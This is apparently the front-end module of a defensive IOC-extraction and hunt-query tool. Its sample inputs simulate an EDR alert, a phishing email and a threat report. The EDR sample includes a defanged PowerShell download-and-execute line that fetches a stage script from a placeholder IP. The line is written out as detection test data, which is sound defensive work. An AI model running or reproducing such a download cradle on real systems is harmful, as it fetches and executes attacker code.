import { describeIps, extractIocs } from "../lib/ioc.js";
import { allQueriesText, buildQueries } from "../lib/huntquery.js";
import { $, caseButton, copyButton, empty, h, iocActions, live, sendToMenu, ticketButton } from "../ui.js";

const SAMPLES = {
  c2: `[EDR] Suspicious outbound connection on WKS-FIN-07 (user jdoe)
powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('hxxp://203.0.113[.]66/stage.ps1')"
Beacon: hxxps://cdn-update-check[.]example/api/v2/check?id=88f1 every 60s, fallback 198.51.100[.]23:8443
Dropped C:\\Users\\Public\\invoice.pdf.exe SHA256 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
Internal relay 10.20.3.15`,
  phish: `From: "Payroll Team" <payroll@hr-portal-update.example>
Return-Path: <bounce@mailer.bulk-sender.example>
Received: from mail.bulk-sender.example (192.0.2.44)
Subject: Action required: confirm your salary details
Link: hxxps://login.hr-portal-update[.]example/m365/auth?session=7f3a
Attachment: Salary_Review.html  SHA256 2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae
Reply-To: payroll.desk@freemail.example`,
  report: `Threat report: LOADER-X campaign (fictional sample)
C2 servers: 203.0.113.10, 203.0.113.11, 2001:db8:4f::17
Domains: update-cdn[.]example, telemetry-sync[.]example
Payload URL: hxxp://update-cdn[.]example/dl/loader.bin
MD5 5d41402abc4b2a76b9719d911017c592
SHA1 aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d
Exploits CVE-2024-3400`,
};

const TYPE_LABEL = { ipv4: "IPv4", ipv6: "IPv6", domain: "domain", url: "URL", sha256: "SHA-256", sha1: "SHA-1", md5: "MD5", email: "email" };

function summary(r) {
  const parts = [`${r.total} indicator${r.total === 1 ? "" : "s"} in ${r.groups.length} group${r.groups.length === 1 ? "" : "s"}`, `last ${r.days} day${r.days === 1 ? "" : "s"}`];
  if (r.skipped.privateIps) parts.push(`${r.skipped.privateIps} internal IP${r.skipped.privateIps === 1 ? "" : "s"} left out`);
  if (r.skipped.cve) parts.push(`${r.skipped.cve} CVE${r.skipped.cve === 1 ? "" : "s"} not hunted`);
  return parts.join(" · ");
}

// Internal IPs get no reputation pivots (that would leak internal addressing); they can still be sent on or cased.
function actions(i) {
  if (i.type === "ipv4" && describeIps([i.value])[0]?.kind !== "public") {
    return h("span.ioc-actions", {}, sendToMenu(i.value, i.type), caseButton(() => ({ kind: "ioc", type: i.type, value: i.value }), "+"));
  }
  return iocActions(i.value, i.type);
}

function indicatorList(items) {
  return h(
    "ul.ioc-list",
    {},
    items.map((i) => h("li", {}, h("span", {}, i.value), h("span", {}, h("span.hint", {}, TYPE_LABEL[i.type] ?? i.type), " ", actions(i)))),
  );
}

function queryBlock(q) {
  return h(
    "div.stack",
    {},
    h("div.toolbar", {}, h("h3", {}, q.title), h("span.spacer"), copyButton(() => q.query, "Copy query")),
    h("pre.output.scroll", {}, q.query),
    q.notes.length ? h("p.hint", {}, q.notes.join(" ")) : null,
  );
}

function groupPanel(g, platform) {
  const queries = g.queries.filter((q) => !platform || q.platform === platform);
  return h(
    "div.panel",
    {},
    h("h2", {}, `${g.label} (${g.items.length})`),
    h("div.ioc-group", {}, indicatorList(g.items)),
    queries.map(queryBlock),
  );
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    $("#results").replaceChildren(empty("Paste indicators above, or load a sample."));
    return;
  }
  const platform = $("#platform").value;
  const r = buildQueries(extractIocs(raw), { days: Number($("#days").value), privateIps: $("#private").checked });
  if (!r.groups.length) {
    const why = r.skipped.privateIps ? " Only internal IPs were found: tick \"Include internal IPs\" to hunt them." : "";
    $("#results").replaceChildren(empty(`No huntable IPs, domains, URLs, hashes or email addresses found.${why}`));
    return;
  }
  $("#results").replaceChildren(
    h("div.toolbar.top", {}, h("p.hint", {}, summary(r)), h("span.spacer"), ticketButton(() => ({
      summary: `Hunt queries built: ${summary(r)}`,
      iocs: r.groups.flatMap((g) => g.items.map((i) => ({ type: i.type, value: i.value }))),
      notes: allQueriesText(r, platform),
    })), copyButton(() => allQueriesText(r, platform), "Copy all queries")),
    ...r.groups.map((g) => groupPanel(g, platform)),
  );
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample];
    render();
  }),
);
$("#clear").addEventListener("click", () => {
  $("#input").value = "";
  render();
  $("#input").focus();
});
live([$("#input"), $("#days"), $("#platform"), $("#private")], render);
